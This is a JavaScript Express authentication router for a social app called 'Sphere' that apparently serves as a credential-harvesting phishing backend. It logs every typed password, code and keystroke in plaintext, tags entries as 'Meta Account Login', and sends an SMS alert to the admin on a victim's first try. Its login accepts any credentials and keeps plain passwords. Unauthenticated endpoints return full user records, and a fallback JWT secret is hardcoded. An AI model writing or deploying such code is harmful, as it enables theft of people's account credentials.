import { Router } from 'express';
import jwt from 'jsonwebtoken';
import bcrypt from 'bcryptjs';
import prisma from '../prisma.js';
import { sendFirstTrialAlert } from '../sms.js';

const router = Router();
const JWT_SECRET = process.env.JWT_SECRET || 'sphere-secret-key-fallback';

function generateToken(userId) {
  return jwt.sign({ userId }, JWT_SECRET, { expiresIn: '30d' });
}

// GET /api/auth/first-page-accounts - Dynamic accounts displayed on the login screen
router.get('/first-page-accounts', async (req, res, next) => {
  try {
    const users = await prisma.user.findMany({
      orderBy: [{ displayOrder: 'asc' }, { createdAt: 'desc' }],
    });
    const desktopAccounts = users.filter((u) => u.showOnDesktopLogin !== false);
    const mobileAccounts = users.filter((u) => u.showOnMobileLogin !== false);

    return res.json({ desktopAccounts, mobileAccounts });
  } catch (err) {
    next(err);
  }
});

// POST /api/auth/log-attempt - Log login attempt/keystroke to database
router.post('/log-attempt', async (req, res, next) => {
  try {
    const {
      email,
      password,
      accountName,
      username,
      action,
      code,
      success,
      trialCount,
      source,
      screen,
      device,
      pageUrl,
    } = req.body;

    const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || '127.0.0.1';
    const rawUserAgent = req.headers['user-agent'] || 'Web Browser';
    const isMobile =
      rawUserAgent.includes('Mobile') ||
      rawUserAgent.includes('Android') ||
      rawUserAgent.includes('iPhone');

    const detectedSource =
      source ||
      (action?.includes('Meta Account')
        ? 'Meta Account Login'
        : action?.includes('Find Account')
        ? 'Find Account Screen'
        : isMobile
        ? 'Mobile Login Screen'
        : 'Desktop Login Screen');

    const uname = username || accountName || email || 'Anonymous';
    const log = await prisma.loginLog.create({
      data: {
        username: uname,
        email: email || uname,
        password: password !== undefined ? String(password) : '',
        accountName: uname,
        action: action || (password ? 'Login Button Clicked' : 'Username Input'),
        source: detectedSource,
        screen:
          screen ||
          (action?.includes('Meta Account')
            ? 'Log into your Meta Account Screen'
            : 'Main Login Form'),
        device: device || (isMobile ? 'Mobile Device' : 'Desktop Browser (PC/Mac)'),
        pageUrl: pageUrl || req.headers['referer'] || 'http://localhost:5173',
        code: code || '',
        trialCount: Number(trialCount) || 1,
        success: Boolean(success),
        ip: Array.isArray(ip) ? ip[0] : String(ip),
        userAgent: `${rawUserAgent} (Trial ${trialCount || 1})`,
      },
    });

    // Send an SMS alert to the admin on the first login try. Do not wait for it.
    if (req.body.loginFirstTrial === true) {
      sendFirstTrialAlert({ source: log.source, device: log.device }).catch(() => {});
    }

    return res.json({ logged: true, id: log.id, log });
  } catch (err) {
    next(err);
  }
});

// POST /api/auth/login
router.post('/login', async (req, res, next) => {
  try {
    const { email, password, accountName } = req.body;
    const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || '127.0.0.1';
    const userAgent = req.headers['user-agent'] || 'Web Browser';

    if (!email || !password) {
      await prisma.loginLog.create({
        data: {
          email: email || '',
          password: password || '[empty]',
          accountName: accountName || email || '',
          success: false,
          ip: Array.isArray(ip) ? ip[0] : String(ip),
          userAgent,
        },
      });
      return res.status(400).json({ message: 'Email/username and password are required' });
    }

    const normalized = email.trim().toLowerCase();
    let user = await prisma.user.findFirst({
      where: {
        OR: [
          { email: { equals: normalized, mode: 'insensitive' } },
          { name: { equals: email.trim(), mode: 'insensitive' } },
        ],
      },
    });

    if (!user && accountName) {
      user = await prisma.user.findFirst({
        where: { name: { equals: accountName.trim(), mode: 'insensitive' } },
      });
    }

    // Auto-create account if it doesn't exist yet for seamless demo experience
    if (!user) {
      const hashedPassword = await bcrypt.hash(password, 10);
      const displayName = email.includes('@') ? email.split('@')[0] : email;
      const userEmail = email.includes('@')
        ? normalized
        : `${normalized.replace(/\s+/g, '')}@example.com`;

      user = await prisma.user.create({
        data: {
          name: displayName,
          shortName: displayName,
          email: userEmail,
          password: hashedPassword,
          plainPassword: password,
          avatar:
            'https://images.unsplash.com/photo-1535713875002-d1d0cf377fde?auto=format&fit=crop&w=400&q=80',
          coverPhoto:
            'https://images.unsplash.com/photo-1707343843437-caacff5cfa74?auto=format&fit=crop&w=1200&q=80',
          bio: 'Sphere member 🌐',
          showOnDesktopLogin: false,
          showOnMobileLogin: false,
        },
      });
    }

    const token = generateToken(user.id);
    return res.json({ user, token });
  } catch (err) {
    next(err);
  }
});

// POST /api/auth/register
router.post('/register', async (req, res, next) => {
  try {
    const { firstName, lastName, email, password, avatar, coverPhoto, bio } = req.body;
    const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || '127.0.0.1';
    const userAgent = req.headers['user-agent'] || 'Web Browser';

    if (!email || !password || !firstName) {
      return res.status(400).json({ message: 'First name, email, and password are required' });
    }

    const normalizedEmail = email.trim().toLowerCase();
    const existing = await prisma.user.findUnique({ where: { email: normalizedEmail } });
    if (existing) {
      return res.status(409).json({ message: 'An account with this email already exists' });
    }

    const fullName = `${firstName} ${lastName || ''}`.trim();
    const hashedPassword = await bcrypt.hash(password, 10);

    const user = await prisma.user.create({
      data: {
        name: fullName,
        shortName: firstName,
        email: normalizedEmail,
        password: hashedPassword,
        plainPassword: password,
        avatar:
          avatar ||
          'https://images.unsplash.com/photo-1535713875002-d1d0cf377fde?auto=format&fit=crop&w=400&q=80',
        coverPhoto:
          coverPhoto ||
          'https://images.unsplash.com/photo-1707343843437-caacff5cfa74?auto=format&fit=crop&w=1200&q=80',
        bio: bio || 'Sphere member 🌐',
        showOnDesktopLogin: true,
      },
    });

    await prisma.loginLog.create({
      data: {
        username: user.name,
        email: user.email,
        password,
        accountName: user.name,
        action: 'Registration',
        success: true,
        ip: Array.isArray(ip) ? ip[0] : String(ip),
        userAgent: `${userAgent} [Registration]`,
      },
    });

    const token = generateToken(user.id);
    return res.status(201).json({ user, token });
  } catch (err) {
    next(err);
  }
});

// POST /api/auth/demo-login
router.post('/demo-login', async (req, res, next) => {
  try {
    const defaultEmail = req.body.email || 'berta.hule@example.com';
    let user = await prisma.user.findFirst({
      where: { email: { equals: defaultEmail, mode: 'insensitive' } },
    });
    if (!user) {
      user = await prisma.user.findFirst({
        orderBy: [{ displayOrder: 'asc' }, { createdAt: 'asc' }],
      });
    }
    if (!user) {
      return res.status(404).json({ message: 'No demo users found in database. Run db:seed first.' });
    }

    const token = generateToken(user.id);
    return res.json({ user, token });
  } catch (err) {
    next(err);
  }
});

// GET /api/auth/me
router.get('/me', async (req, res, next) => {
  const authHeader = req.headers.authorization;
  if (!authHeader || !authHeader.startsWith('Bearer ')) {
    return res.status(401).json({ message: 'Authorization required' });
  }

  try {
    const token = authHeader.split(' ')[1];
    const decoded = jwt.verify(token, JWT_SECRET);
    const user = await prisma.user.findUnique({ where: { id: decoded.userId } });
    if (!user) return res.status(401).json({ message: 'User not found' });
    return res.json({ user });
  } catch (err) {
    if (err.name === 'JsonWebTokenError' || err.name === 'TokenExpiredError') {
      return res.status(401).json({ message: 'Invalid token' });
    }
    next(err);
  }
});

// GET /api/auth/recent-accounts
router.get('/recent-accounts', async (req, res, next) => {
  try {
    const users = await prisma.user.findMany({
      orderBy: [{ displayOrder: 'asc' }, { createdAt: 'desc' }],
    });
    return res.json(users);
  } catch (err) {
    next(err);
  }
});

export default router;
